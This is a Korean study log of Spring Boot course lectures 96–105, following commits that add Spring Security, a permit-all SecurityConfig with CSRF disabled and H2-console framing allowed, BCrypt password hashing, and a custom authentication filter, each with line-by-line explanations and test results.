- **[26]** 스프링 시큐리티 스타터입니다. 다른 스타터처럼 버전을 적지 않았는데, 스프링부트 4.2.0이 버전을 관리하기 때문입니다. 이 한 줄만으로 스프링부트가 시큐리티를 자동 설정해서, 별도 설정이 없어도 96강에서 설명한 기본 동작(로그인하지 않은 요청은 모두 막기)이 켜집니다.
- **[27]** springdoc 줄은 바뀌지 않았습니다. 이 레포는 강의(3.2.0)보다 최신인 3.2.1을 씁니다.
- **[38]** 테스트용 시큐리티 스타터입니다. 이 레포의 다른 스타터들(`...-data-jpa-test`, `...-webmvc-test`)과 같은 짝 구성입니다.

**테스트 결과**: `./gradlew test` 37개 중 33개 실패

- 실패: `ApiV1MemberControllerTest > 회원가입`
- 실패: `ApiV1MemberControllerTest > 로그인`
- 실패: `ApiV1MemberControllerTest > 내 정보`
- 실패: `ApiV1MemberControllerTest > 내 정보, with apiKey Cookie`
- 실패: `ApiV1MemberControllerTest > 로그아웃`
- 실패: `ApiV1MemberControllerTest > 엑세스 토큰이 만료되었거나 유효하지 않다면 apiKey를 통해서 재발급`
- 실패: `ApiV1PostControllerTest > 글 작성`
- 실패: `ApiV1PostControllerTest > 글 수정`
- 실패: `ApiV1PostControllerTest > 글 삭제`
- 실패: `ApiV1PostControllerTest > 글 단건조회`
- 실패: `ApiV1PostControllerTest > 글 다건조회`
- 실패: `ApiV1PostControllerTest > 글 단건조회, 404`
- 실패: `ApiV1PostControllerTest > 글 작성, without title`
- 실패: `ApiV1PostControllerTest > 글 작성, without content`
- 실패: `ApiV1PostControllerTest > 글 작성, with wrong json syntax`
- 실패: `ApiV1PostControllerTest > 글 쓰기, without authorization header`
- 실패: `ApiV1PostControllerTest > 글 쓰기, with wrong authorization header`
- 실패: `ApiV1PostControllerTest > 글 수정, without permission`
- 실패: `ApiV1PostControllerTest > 글 삭제, without permission`
- 실패: `ApiV1PostControllerTest > 글 쓰기, with wrong apiKey, with valid accessToken`
- 실패: `ApiV1PostControllerTest > 글 쓰기, with wrong apiKey cookie, with valid accessToken cookie`
- 실패: `ApiV1AdmPostControllerTest > count`
- 실패: `ApiV1PostCommentControllerTest > 댓글 단건조회`
- 실패: `ApiV1PostCommentControllerTest > 댓글 다건조회`
- 실패: `ApiV1PostCommentControllerTest > 댓글 삭제`
- 실패: `ApiV1PostCommentControllerTest > 댓글 수정`
- 실패: `ApiV1PostCommentControllerTest > 댓글 작성`
- 실패: `ApiV1PostCommentControllerTest > 댓글 수정, without permission`
- 실패: `ApiV1PostCommentControllerTest > 댓글 삭제, without permission`
- 실패: `ApiV1AdmMemberControllerTest > 다건조회`
- 실패: `ApiV1AdmMemberControllerTest > 단건조회`
- 실패: `ApiV1AdmMemberControllerTest > 다건조회, without permission`
- 실패: `ApiV1AdmMemberControllerTest > 단건조회, without permission`

## 97강: 시큐리티 설정으로 모든 요청 허용, h2-console 접근 허용, CSRF 비활성화

96강에서 의존성만 넣었더니 시큐리티가 기본 설정대로 모든 요청을 막았습니다. 이번 강에서는 `SecurityConfig`를 만들어 **우리가 정한 규칙**으로 시큐리티를 설정합니다. 아직 시큐리티가 우리 인증 방식을 모르므로, 우선은 시큐리티가 아무것도 막지 않게 해서 지금까지처럼 컨트롤러 안의 인증·인가(`rq.getActor()`, `isAdmin()` 등)가 그대로 동작하게 합니다.

설정할 것은 세 가지입니다.

- **모든 요청 허용**: 일단 시큐리티가 어떤 요청도 막지 않게 합니다.
- **h2-console 접근 허용**: 개발 중에 쓰는 H2 콘솔 화면이 시큐리티 때문에 깨지지 않게 합니다.
- **CSRF 비활성화**: 시큐리티 기본값인 CSRF 방어를 끕니다. REST API에서 왜 꺼도 되는지는 98강에서 설명합니다.

### 커밋 095: `SecurityConfig` 추가, 모든 요청 허용·h2-console 허용·CSRF 비활성화 (97강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/security/SecurityConfig.java` | 새 파일. `SecurityFilterChain` 빈을 직접 정의해 모든 요청 허용, 같은 출처 프레임 허용, CSRF 비활성화 |

시큐리티의 기본 설정 대신 우리가 만든 `SecurityFilterChain`이 쓰이게 됩니다. 시큐리티는 이제 요청을 막지 않고, 인증·인가는 지금까지처럼 컨트롤러 안에서 일어납니다.

#### 코드 상세 설명

> 줄 번호는 095 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `SecurityConfig.java`**

```java
11  @Configuration
12  @RequiredArgsConstructor
13  public class SecurityConfig {
14      @Bean
15      public SecurityFilterChain filterChain(HttpSecurity http) {
16          http
17                  .authorizeHttpRequests(
18                          auth -> auth
19                                  .requestMatchers("/favicon.ico").permitAll()
20                                  .requestMatchers("/h2-console/**").permitAll()
21                                  .requestMatchers("/**").permitAll()
22                                  .anyRequest().authenticated()
23                  )
24                  .headers(
25                          headers -> headers
26                                  .frameOptions(
27                                          HeadersConfigurer.FrameOptionsConfig::sameOrigin
28                                  )
29                  )
30                  .csrf(AbstractHttpConfigurer::disable);
31
32          return http.build();
33      }
34  }
```

- **[11]** `@Configuration`은 이 클래스가 스프링 설정 클래스이고, 안의 `@Bean` 메서드가 돌려주는 객체를 빈으로 등록하라는 표시입니다. 패키지는 `com.back.global.security`로, 앞으로 시큐리티 관련 클래스를 여기에 모읍니다.
- **[12]** `@RequiredArgsConstructor`는 `final` 필드를 받는 생성자를 만들어 주는 롬복 어노테이션인데, 지금은 `final` 필드가 없어서 하는 일이 없습니다. 105강에서 필드가 생깁니다.
- **[14~15]** `SecurityFilterChain`은 "시큐리티가 요청마다 거치게 할 필터들과 규칙의 묶음"입니다. 이 빈을 직접 등록하면 96강에서 본 기본 설정 대신 이 설정이 쓰입니다. 스프링이 설정용 객체 `HttpSecurity`를 파라미터로 넣어 주고, 우리는 거기에 규칙을 적은 뒤 [32]에서 `http.build()`로 완성된 필터 체인을 만들어 돌려줍니다.
- **[17~23]** `authorizeHttpRequests`는 **어떤 URL에 누가 접근할 수 있는지(인가 규칙)** 를 정합니다. `auth -> auth....`는 규칙을 적는 람다입니다.
  - `requestMatchers("경로").permitAll()`은 그 경로를 누구에게나(로그인하지 않아도) 허용합니다. `/h2-console/**`의 `**`는 그 아래 모든 하위 경로를 뜻합니다.
  - 규칙은 **위에서부터 차례로 맞춰 보고 처음 맞는 규칙**이 적용됩니다. [21]의 `/**`는 모든 경로에 맞으므로, 결국 **모든 요청이 허용**됩니다. 강의 제목의 "모든 요청 허용"이 이 줄입니다.
  - [22]의 `anyRequest().authenticated()`는 "나머지 요청은 로그인한 사용자만"이라는 뜻이지만, [21]에서 이미 모든 요청이 걸러지므로 지금은 적용될 요청이 없습니다. [21]을 지우거나 좁히면 그때부터 의미가 생기는 줄입니다.
- **[24~29]** 응답 헤더 설정입니다. 시큐리티는 기본적으로 응답 페이지가 다른 페이지의 프레임(`<iframe>` 등) 안에 표시되지 못하게 막는데, H2 콘솔 화면은 프레임으로 만들어져 있어서 이대로는 화면이 깨집니다. `frameOptions(... ::sameOrigin)`은 **같은 출처(우리 서버) 페이지 안에서는 프레임을 허용**하도록 바꿉니다. `HeadersConfigurer.FrameOptionsConfig::sameOrigin`은 `frame -> frame.sameOrigin()`을 짧게 쓴 메서드 참조입니다.
- **[30]** `csrf(AbstractHttpConfigurer::disable)`로 CSRF 방어를 끕니다(`csrf -> csrf.disable()`과 같습니다). 시큐리티는 기본적으로 CSRF 토큰이 없는 `POST`·`PUT`·`DELETE` 같은 요청을 거절하므로, 켜 두면 글 쓰기·로그인 같은 우리 API가 막힙니다. REST API에서 꺼도 되는 이유는 98강에서 봅니다.

**테스트 결과**: `./gradlew test` 전체 통과 (37개)

## 98강: REST API에서 CSRF 방어를 하지 않아도 되는 이유, 쿠키의 SameSite 속성 (커밋 없음)

97강에서 CSRF 방어를 껐습니다. 코드는 바꾸지 않고, REST API 구현에서 일반적으로 그래도 되는 이유를 쿠키의 **SameSite 속성**과 함께 정리합니다.

**쿠키의 SameSite 속성 비교**

| 옵션 | 설명 | 쿠키 전송 조건 | 보안성 |
|---|---|---|---|
| `None` | 모든 상황에서 쿠키 전송 | 크로스 사이트 요청 포함 | 낮음(HTTPS 필수) |
| `Lax` | 동일 사이트는 허용 + 크로스 사이트는 GET만 허용 | 완전히 같은 사이트 + 크로스 사이트의 링크, GET 폼 전송 등 | 보통 |
| `Strict` | 동일 사이트에서만 쿠키 전송 | 완전히 같은 사이트만 | 높음 |

- 2020년 이후 대부분의 브라우저에서 SameSite의 기본값은 `Lax`로 바뀌었습니다. 따로 적지 않으면 `Lax`가 적용됩니다.
- SameSite는 쿠키가 **언제, 어디서 전송되는지** 제어하므로 CSRF 같은 보안 문제에 영향을 줍니다. `Lax`라면 다른 사이트에서 우리 서버로 보내는 `POST`·`PUT`·`DELETE` 요청에는 쿠키가 실리지 않습니다.

**CSRF에 안전하려면 지켜야 하는 기본 전제**

- 회원정보 변경, 글 작성/삭제처럼 중요한 상태 변경 요청은 `GET`이 아니라 `POST`, `PUT`, `DELETE` 등으로 처리합니다. 지금까지 만든 API가 모두 그렇게 되어 있습니다.
- CORS 정책으로 허용할 도메인·메서드·헤더를 엄격히 관리합니다.

**클라이언트 인증정보 저장소 선택 가이드** (아래 두 방식 모두 CSRF에 안전합니다)

| | 방법 1 | 방법 2 |
|---|---|---|
| 상황 | 도메인을 보유하고 있고, 프론트와 백의 도메인을 맞출 수 있음(예: `www.slog.gg`, `api.slog.gg`) | 그 외의 경우 |
| 추천 저장소 | 쿠키(`HttpOnly`, `SameSite: Lax`) | `localStorage` |
| 요청 방법 | `fetch` 옵션에 `credentials: "include"` 필수 | `fetch`할 때 `Authorization` 헤더에 인증정보를 직접 넣음 |

- 방법 1에서 SameSite를 `Strict`로 해도 되지만, 큰 이유가 없다면 `Lax`가 좋습니다.
- `credentials: "include"`가 필요한 이유: 쿠키 입장에서 `www.slog.gg`와 `api.slog.gg`는 같은 사이트(SameSite)지만, Origin 기준으로 보면 다른 출처(Cross-Origin)입니다. 그래서 이 옵션이 없으면 쿠키가 전송되지 않습니다.

이 서버는 47강부터 **쿠키와 `Authorization` 헤더를 둘 다** 받으므로, 두 방법 중 어느 쪽으로 쓰는 클라이언트도 지원합니다.

## 99강: 스프링 시큐리티가 잘 작동하는 미래의 모습 (커밋 없음)

코드는 바꾸지 않고, 시큐리티 작업이 끝났을 때의 모습을 미리 봅니다. 예로 94강의 관리자용 글 통계 API를 씁니다.

**`ApiV1AdmPostController`의 현재와 미래**

지금은 `count` 메서드 안에서 직접 인증(`rq.getActor()`)과 인가(`actor.isAdmin()`)를 합니다. 시큐리티가 제대로 작동하면 이 부분이 컨트롤러에서 사라집니다. 강의 노트의 "미래의 소스코드"에서 지워지는 줄만 보면 다음과 같습니다.

```java
    private final PostService postService;
    // private final Rq rq; // 제거

    @GetMapping("/count")
    public AdmPostCountResBody count() {
        // Member actor = rq.getActor(); // 제거

        // if (!actor.isAdmin()) // 제거
        //   throw new ServiceException("403-1", "권한이 없습니다."); // 제거

        return new AdmPostCountResBody(
                postService.count()
        );
    }
```

액션 메서드에는 본래 할 일(글 개수 세기)만 남습니다. 95강에서 본 "입구컷"을 액션 메서드 바깥으로 완전히 옮기는 셈입니다.

**인증/인가 과정의 현재와 미래**

| 현재 | 우리가 바라는 것 |
|---|---|
| 1. `GET /api/v1/adm/posts/count` 요청 발생 | 1. `GET /api/v1/adm/posts/count` 요청 발생 |
| 2. `ApiV1AdmPostController::count` 실행 | 2. 스프링 시큐리티 작동: 인증, 인가 |
| 3. (메서드 안에서) 인증, 인가 | 3. `ApiV1AdmPostController::count` 실행 |

**시큐리티가 모르는 것들**

그런데 시큐리티에게 인증·인가를 맡기려면 걸림돌이 있습니다. 시큐리티는 우리 시스템에 대해 아는 것이 없습니다.

- DB(JPA, `Member` 엔티티, `MemberRepository`)를 모릅니다.
- JWT(엑세스 토큰)를 모릅니다.
- apiKey(리프레시 토큰)를 모릅니다.
- 우리가 엑세스 토큰과 리프레시 토큰을 같이 쓴다는 것을 모릅니다.
- 우리가 `Authorization` 헤더 방식과 쿠키 방식을 동시에 허용한다는 것을 모릅니다.

그래서 앞으로의 작업은 "우리 방식의 인증 정보를 시큐리티가 알아듣게 알려 주는 것"이 됩니다(100~103강).

## 100강: 스프링 시큐리티는 액션 메서드가 실행되기 전에 작동한다 (커밋 없음)

99강에서 바란 순서(시큐리티가 먼저, 액션 메서드는 나중)가 실제로 가능한 이유를 봅니다. 웹 요청이 들어오면 시큐리티는 컨트롤러의 액션 메서드(예: `@GetMapping`을 붙인 메서드)보다 **먼저** 동작합니다. 이를 이해하려면 **필터**와 **인터셉터**를 알아야 합니다.

| | 필터(Filter) | 인터셉터(Interceptor) |
|---|---|---|
| 동작 시점 | 요청이 서버에 도착하면 **가장 먼저** 가로챔 | 필터 **다음** 단계 |
| 하는 일 | 요청을 검사하거나 가공 | 로그인한 사용자인지, 특정 권한이 있는지 추가로 체크 |
| 비유 | 학교에 들어올 때 학생증을 검사하는 경비 아저씨 | 교실에 들어가기 전 한 번 더 확인하는 선생님 |

- 스프링 시큐리티의 핵심 기능(인증·인가)은 **필터**에서 이루어집니다.
- 시큐리티는 필터로 액션 메서드가 실행되기 전에 "이 사용자가 누구인지", "권한이 있는지"를 먼저 확인합니다.
- 권한이 없으면 액션 메서드는 **아예 실행되지 않고** 바로 거절(403 에러 등)됩니다.

## 101강: 시큐리티는 보안을 위해 자기 스타일대로 움직인다, 우리가 시큐리티에게 맞춰야 한다 (커밋 없음)

코드는 바꾸지 않습니다. 강의 노트에는 제목만 있습니다.

99강에서 본 것처럼 시큐리티는 우리의 DB, JWT, apiKey, 헤더·쿠키 동시 허용 방식을 모릅니다. 그렇다고 시큐리티가 우리 방식에 맞춰 바뀌지는 않습니다. 시큐리티는 보안을 위해 정해진 자기 방식대로 움직이므로, **우리 쪽에서 시큐리티가 이해하는 형태로 맞춰 주어야** 합니다. 구체적으로 어디에서 어떻게 맞출지는 102강에서 봅니다.

## 102강: 시큐리티 필터 중에 최종적으로 인증 여부를 평가하는 필터가 있다 (커밋 없음)

코드는 바꾸지 않습니다. 100강에서 시큐리티는 여러 필터로 동작한다고 했습니다. 그 많은 필터 중에 **최종적으로 인증이 되었는지 안 되었는지 평가하는 필터**가 있고, 강의에서는 이것을 `UsernamePasswordAuthenticationFilter`로 짚습니다.

- 이 필터가 작동하기 **전에** 우리가 직접 구현한 필터가 먼저 작동하게 해야 합니다.
- 우리 필터에서는 **우리의 인증 방식(apiKey, 엑세스 토큰)을 시큐리티가 이해할 수 있는 형태로** 바꿉니다.
- 그래야 이후에 실행되는 필터(`UsernamePasswordAuthenticationFilter`)가 올바르게 판단할 수 있습니다.

**우리가 만든 필터가 작동하는 타이밍**

1. `GET /api/v1/adm/posts/count` 요청 발생
2. 스프링 시큐리티 작동
   1. **우리가 직접 만든 필터 작동**: 이후의 시큐리티 인증·인가가 잘 작동하도록 준비합니다. 시큐리티는 JWT, apiKey 등을 모르기 때문에 필요한 작업입니다.
   2. 인증
   3. 인가
3. `ApiV1AdmPostController::count` 실행

이 "우리가 만든 필터"를 105강에서 실제로 추가합니다.

## 103강: 타임리프보다 REST API에서 시큐리티 작업이 많은 이유 (커밋 없음)

코드는 바꾸지 않습니다. 왜 이렇게 많은 준비(99~102강)가 필요한지 정리합니다.

| | 타임리프 기반 전통적인 웹사이트 | REST API + JWT |
|---|---|---|
| 인증 정보 전달 | 폼 로그인, 세션, 쿠키 등 웹 표준 방식 | 토큰(JWT 등)을 HTTP 헤더(`Authorization` 등)로 전달 |
| 시큐리티 기본 기능과의 궁합 | 시큐리티가 이미 많은 부분을 자동으로 처리 | 시큐리티의 기본 동작과 다름 |
| 우리가 할 일 | 기본 제공 인증/인가 기능만으로 대부분 해결 | 필터 추가, 인증 객체 생성 등으로 시큐리티가 이해하도록 변환 |

- 타임리프에서는 시큐리티가 알아서 다 해 줍니다.
- REST API + JWT에서는 "우리만의 인증 방식"을 "스프링 시큐리티가 이해할 수 있는 방식"으로 바꿔 주는 추가 작업(인증 방법 커스터마이징)이 꼭 필요합니다. 101강의 "우리가 시큐리티에게 맞춰야 한다"가 바로 이 작업입니다.

## 104강: 비밀번호 암호화

지금까지 회원 비밀번호는 입력한 값 그대로(`1234`) DB에 저장했고, 로그인할 때도 `equals`로 그대로 비교했습니다. 이번 강에서는 시큐리티가 제공하는 `PasswordEncoder`로 **비밀번호를 암호화해서 저장**합니다.

**비밀번호를 암호화해서 DB에 저장해야 하는 이유**

1. 해킹당했을 때 비밀번호 원문이 털리는 것을 막을 수 있습니다.
2. 내부 직원(개발자)이 악의적인 목적으로 활용하는 것을 막을 수 있습니다.
3. 법으로 정해져 있습니다.

**복호화가 불가능한 암호 알고리즘을 쓰는 이유**

- 비밀번호를 그냥 저장하면 누군가 서버를 해킹했을 때 그대로 노출됩니다. 그래서 암호화해서 저장하는데, 이때 **복호화가 불가능한** 알고리즘을 씁니다. 암호화된 값을 다시 원래 비밀번호로 되돌릴 수 없다는 뜻입니다.
- 해커가 암호화된 비밀번호를 가져가도 원래 비밀번호를 알 수 없으므로, 계정에 쉽게 접근하지 못합니다.
- 그러면 로그인은 어떻게 확인할까요? 입력한 비밀번호를 **같은 방식으로 암호화해서**, 저장된 암호화 값과 비교합니다. 맞으면 로그인 성공입니다.

### 커밋 096: `PasswordEncoder`로 회원가입 시 비밀번호 암호화, 로그인 시 `checkPassword`로 비교 (104강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/security/SecurityConfig.java` | `BCryptPasswordEncoder`를 `PasswordEncoder` 빈으로 등록 |
| `src/main/java/com/back/domain/member/member/service/MemberService.java` | `PasswordEncoder` 주입. `join`에서 비밀번호를 암호화해 저장, 비밀번호 확인 메서드 `checkPassword` 추가 |
| `src/main/java/com/back/domain/member/member/controller/ApiV1MemberController.java` | `login`의 `equals` 비교를 `memberService.checkPassword` 호출로 교체 |

이제 DB의 `password` 칼럼에는 암호화된 값이 저장되고, 로그인할 때는 `PasswordEncoder.matches`로 비교합니다. 샘플 회원(`BaseInitData`)도 `memberService.join`으로 만들어지므로 함께 암호화되고, 테스트의 로그인 요청은 여전히 `1234`로 성공합니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 비밀번호가 맞음 | `POST /api/v1/members/login` (`password: "1234"`) | 바뀌지 않음(`200-1`) |
| 비밀번호가 틀림 | `POST /api/v1/members/login` (틀린 `password`) | 103강까지 `401-2` → 이번 커밋부터 `401-1`, 메시지는 "비밀번호가 일치하지 않습니다." 그대로 |

#### 코드 상세 설명

> 줄 번호는 096 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `SecurityConfig.java`**

```java
 9  import org.springframework.security.crypto.bcrypt.BCryptPasswordEncoder;
10  import org.springframework.security.crypto.password.PasswordEncoder;
...
16      @Bean
17      public PasswordEncoder passwordEncoder() {
18          return new BCryptPasswordEncoder();
19      }
```

- **[16~19]** `PasswordEncoder`는 시큐리티가 제공하는 비밀번호 암호화 인터페이스이고, `BCryptPasswordEncoder`는 그 구현체 중 하나(BCrypt 알고리즘)입니다. 104강에서 말한 **복호화가 불가능한** 방식입니다.
  - 반환 타입을 인터페이스(`PasswordEncoder`)로 두었으므로, 이 빈을 쓰는 쪽은 BCrypt인지 몰라도 됩니다. 나중에 알고리즘을 바꿀 때 이 메서드만 고치면 됩니다.
  - `@Bean`으로 등록했으므로 `MemberService`처럼 필요한 곳에서 생성자 주입으로 받아 쓸 수 있습니다.

**② `MemberService.java`**

```java
 7  import org.springframework.security.crypto.password.PasswordEncoder;
...
16  public class MemberService {
17      private final AuthTokenService authTokenService;
18      private final PasswordEncoder passwordEncoder;
19
20      private final MemberRepository memberRepository;
...
26      public Member join(String username, String password, String nickname) {
27          findByUsername(username)
28                  .ifPresent(_ -> {
29                      throw new ServiceException("409-1", "이미 존재하는 아이디입니다.");
30                  });
31
32          password = passwordEncoder.encode(password);
33
34          Member member = new Member(username, password, nickname);
35
36          return memberRepository.save(member);
37      }
38
39      public void checkPassword(Member member, String password) {
40          if (!passwordEncoder.matches(password, member.getPassword()))
41              throw new ServiceException("401-1", "비밀번호가 일치하지 않습니다.");
42      }
```

- **[18]** `final` 필드이므로 클래스의 `@RequiredArgsConstructor`가 만든 생성자로 [①]의 `PasswordEncoder` 빈이 주입됩니다.
- **[32]** `encode`는 원래 비밀번호를 암호화한 문자열을 돌려줍니다. 파라미터 `password`를 암호화된 값으로 바꿔치기한 뒤 [34]에서 `Member`를 만들므로, DB에는 원문 대신 암호화된 값이 저장됩니다. 회원가입 API와 `BaseInitData`의 샘플 회원 생성이 모두 이 `join`을 거치므로 두 경로 모두 암호화됩니다.
- **[39~42]** 비밀번호 확인을 서비스로 옮긴 메서드입니다. `matches(입력한 원문, 저장된 암호화 값)`은 104강에서 말한 "입력한 비밀번호를 같은 방식으로 암호화해서 저장된 값과 비교"를 해 주고, 맞으면 `true`를 돌려줍니다. 틀리면 `ServiceException`을 던집니다.
  - 암호화된 값을 원문으로 되돌릴 수 없으므로, 예전처럼 `member.getPassword().equals(...)`로는 비교할 수 없습니다. 반드시 `matches`를 써야 합니다.
  - 결과 코드가 예전 컨트롤러의 `401-2`가 아니라 `401-1`로 바뀌었습니다. "존재하지 않는 아이디입니다."와 같은 코드가 되었는데, 강의 원본 그대로입니다. 이 경우를 검사하는 테스트는 없습니다.

**③ `ApiV1MemberController.java`**

```java
84          Member member = memberService.findByUsername(reqBody.username())
85                  .orElseThrow(() -> new ServiceException("401-1", "존재하지 않는 아이디입니다."));
86
87          memberService.checkPassword(
88                  member,
89                  reqBody.password()
90          );
91
92          String accessToken = memberService.genAccessToken(member);
```

- **[87~90]** 예전의 `if (!member.getPassword().equals(reqBody.password())) throw ...` 두 줄이 `checkPassword` 호출로 바뀌었습니다. 비밀번호가 틀리면 그 안에서 예외가 나므로 [92] 이후(토큰 발급, 쿠키 생성)로 넘어가지 않습니다. 컨트롤러는 "비밀번호를 어떻게 비교하는지" 몰라도 되게 되었습니다.

**참고.** 개발 모드 DB는 파일(`application-dev.yaml`의 `jdbc:h2:./db_dev`)이고, `BaseInitData.work1`은 회원이 이미 있으면 샘플 회원을 만들지 않습니다. 따라서 이 커밋 전에 만들어진 `db_dev`가 남아 있으면 샘플 회원의 비밀번호가 원문 그대로여서 `matches`가 실패합니다. 개발 서버에서 로그인하려면 `db_dev` 파일을 지우고 다시 실행해 샘플 회원을 새로 만들어야 합니다.

**테스트 결과**: `./gradlew test` 전체 통과 (37개)

## 105강: `UsernamePasswordAuthenticationFilter` 전에 작동하는 커스텀 필터 추가

102강에서 정한 계획을 실행에 옮깁니다. 시큐리티가 최종적으로 인증 여부를 평가하는 `UsernamePasswordAuthenticationFilter`보다 **먼저** 작동하는 우리 필터 `CustomAuthenticationFilter`를 만듭니다. 이 필터에서 나중에 apiKey·엑세스 토큰을 시큐리티가 이해하는 형태로 바꿔 줄 예정이지만, 이번 강에서는 아직 그 작업은 하지 않고 **필터가 원하는 타이밍에 실제로 실행되는지**만 로그로 확인합니다.

105강은 커밋 네 개입니다. 요청 URI를 출력하는 필터를 만들고(097), `SecurityConfig`에서 `UsernamePasswordAuthenticationFilter` 바로 앞에 끼워 넣습니다(098). 이어서 `System.out.println`을 `logger.debug`로 바꾸는데, 로그 레벨이 맞지 않아 출력되지 않으므로(099) `com.back` 패키지의 로그 레벨을 `DEBUG`로 낮춥니다(100).

### 커밋 097: 요청 URI를 출력하는 `CustomAuthenticationFilter` 추가 (105강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/security/CustomAuthenticationFilter.java` | 새 파일. `OncePerRequestFilter`를 상속해 요청 URI를 콘솔에 출력하고 다음 필터로 넘기는 필터 |

앞으로 인증 정보를 변환할 우리 필터의 뼈대입니다. 지금은 요청이 지나갈 때 URI를 한 줄 출력하는 것 말고는 아무것도 하지 않습니다. 시큐리티 필터 체인 안의 위치는 다음 커밋(098)에서 지정합니다.

#### 코드 상세 설명

> 줄 번호는 097 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `CustomAuthenticationFilter.java`**

```java
13  @Component
14  @RequiredArgsConstructor
15  public class CustomAuthenticationFilter extends OncePerRequestFilter {
16      @Override
17      protected void doFilterInternal(HttpServletRequest request, HttpServletResponse response, FilterChain filterChain) throws ServletException, IOException {
18          System.out.println("CustomAuthenticationFilter: Processing request for " + request.getRequestURI());
19
20          filterChain.doFilter(request, response);
21      }
22  }
```

- **[13]** `@Component`로 이 필터를 스프링 빈으로 등록합니다. 다음 커밋에서 `SecurityConfig`가 이 빈을 주입받아 필터 체인에 넣습니다.
- **[14]** `final` 필드가 아직 없으므로 지금은 하는 일이 없습니다.
- **[15]** `OncePerRequestFilter`는 스프링이 제공하는 필터의 기반 클래스로, 이름 그대로 **한 요청에 한 번만** 실행되는 것을 보장합니다. 이 클래스를 상속하면 `doFilterInternal` 하나만 구현하면 됩니다.
- **[17]** 필터의 본체입니다. 요청(`request`), 응답(`response`)과 함께 **나머지 필터들의 줄**인 `filterChain`을 받습니다. 100강에서 본 것처럼 필터는 액션 메서드보다 먼저 요청을 가로채므로, 이 시점에는 아직 컨트롤러가 실행되지 않았습니다.
- **[18]** 필터가 실행되었는지 확인하려고 요청 URI(예: `/api/v1/adm/posts/count`)를 콘솔에 출력합니다. 다음 커밋들에서 로거로 바꿉니다.
- **[20]** `filterChain.doFilter(request, response)`는 "내 일은 끝났으니 **다음 필터로 넘겨라**"입니다. 이 줄이 없으면 요청이 여기서 멈춰 컨트롤러까지 가지 못합니다. 나중에 이 줄 앞에서 인증 정보를 준비해 두면, 뒤따르는 시큐리티 필터와 컨트롤러가 그것을 쓰게 됩니다.

**테스트 결과**: `./gradlew test` 전체 통과 (37개)

### 커밋 098: `CustomAuthenticationFilter`를 `UsernamePasswordAuthenticationFilter` 바로 앞에 배치 (105강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/security/SecurityConfig.java` | `CustomAuthenticationFilter`를 주입받아 `addFilterBefore`로 `UsernamePasswordAuthenticationFilter` 앞에 추가 |

102강에서 말한 "정확한 타이밍"을 지정합니다. 우리 필터가 시큐리티 필터 체인 안에서, 인증 여부를 최종 평가하는 `UsernamePasswordAuthenticationFilter` **바로 전에** 실행됩니다.

#### 코드 상세 설명

> 줄 번호는 098 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `SecurityConfig.java`**

```java
12  import org.springframework.security.web.authentication.UsernamePasswordAuthenticationFilter;
13
14  @Configuration
15  @RequiredArgsConstructor
16  public class SecurityConfig {
17      private final CustomAuthenticationFilter customAuthenticationFilter;
...
40                  .csrf(AbstractHttpConfigurer::disable)
41                  .addFilterBefore(customAuthenticationFilter, UsernamePasswordAuthenticationFilter.class);
42
43          return http.build();
```

- **[15, 17]** 97강부터 붙어 있던 `@RequiredArgsConstructor`가 이제 쓸모를 얻습니다. `final` 필드 `customAuthenticationFilter`를 받는 생성자가 만들어지고, 097에서 `@Component`로 등록한 필터 빈이 주입됩니다.
- **[41]** `addFilterBefore(넣을 필터, 기준 필터 클래스)`는 시큐리티 필터 체인에서 **기준 필터 바로 앞에** 우리 필터를 끼워 넣습니다. 기준은 `UsernamePasswordAuthenticationFilter.class`이므로, 102강의 그림대로 "우리 필터 → (인증 평가) → 인증·인가 → 컨트롤러" 순서가 됩니다.
  - [40]의 끝에 있던 `;`가 [41]로 옮겨 가며 메서드 체인이 한 단계 이어졌습니다.

**테스트 결과**: `./gradlew test` 전체 통과 (37개)

### 커밋 099: `System.out.println` 대신 `logger.debug` 사용, 아직은 출력되지 않음 (105강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/security/CustomAuthenticationFilter.java` | 요청 URI 출력을 `System.out.println`에서 `logger.debug`로 교체 |

콘솔 직접 출력 대신 로거를 씁니다. 그런데 강의 커밋 메시지대로 **로그 레벨이 맞지 않아서 이 로그는 출력되지 않습니다**. 다음 커밋(100)에서 로그 레벨을 조정합니다.

#### 코드 상세 설명

> 줄 번호는 099 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `CustomAuthenticationFilter.java`**

```java
15  public class CustomAuthenticationFilter extends OncePerRequestFilter {
16      @Override
17      protected void doFilterInternal(HttpServletRequest request, HttpServletResponse response, FilterChain filterChain) throws ServletException, IOException {
18          logger.debug("Processing request for " + request.getRequestURI());
19
20          filterChain.doFilter(request, response);
21      }
22  }
```

- **[18]** `logger`는 이 클래스에서 선언하지 않았는데도 쓸 수 있습니다. 부모 쪽(`OncePerRequestFilter`가 상속하는 스프링의 필터 기반 클래스)에 이미 `logger` 필드가 있기 때문입니다. 그래서 import도 추가되지 않았습니다.
  - `debug`는 로그 레벨 중 **DEBUG** 레벨로 남긴다는 뜻입니다. 로그는 레벨(TRACE < DEBUG < INFO < WARN < ERROR)마다 출력할지 말지를 설정으로 정할 수 있어서, `System.out.println`과 달리 코드를 지우지 않고도 켜고 끌 수 있습니다.
  - 따로 설정하지 않은 패키지는 INFO 이상만 출력하므로 DEBUG 로그인 이 줄은 보이지 않습니다.
  - 로거가 클래스 이름을 알고 있으므로, 메시지 앞의 `"CustomAuthenticationFilter: "`는 지웠습니다.

**테스트 결과**: `./gradlew test` 전체 통과 (37개)

### 커밋 100: `com.back` 패키지의 로그 레벨을 `DEBUG`로 (105강)

**변경 파일**

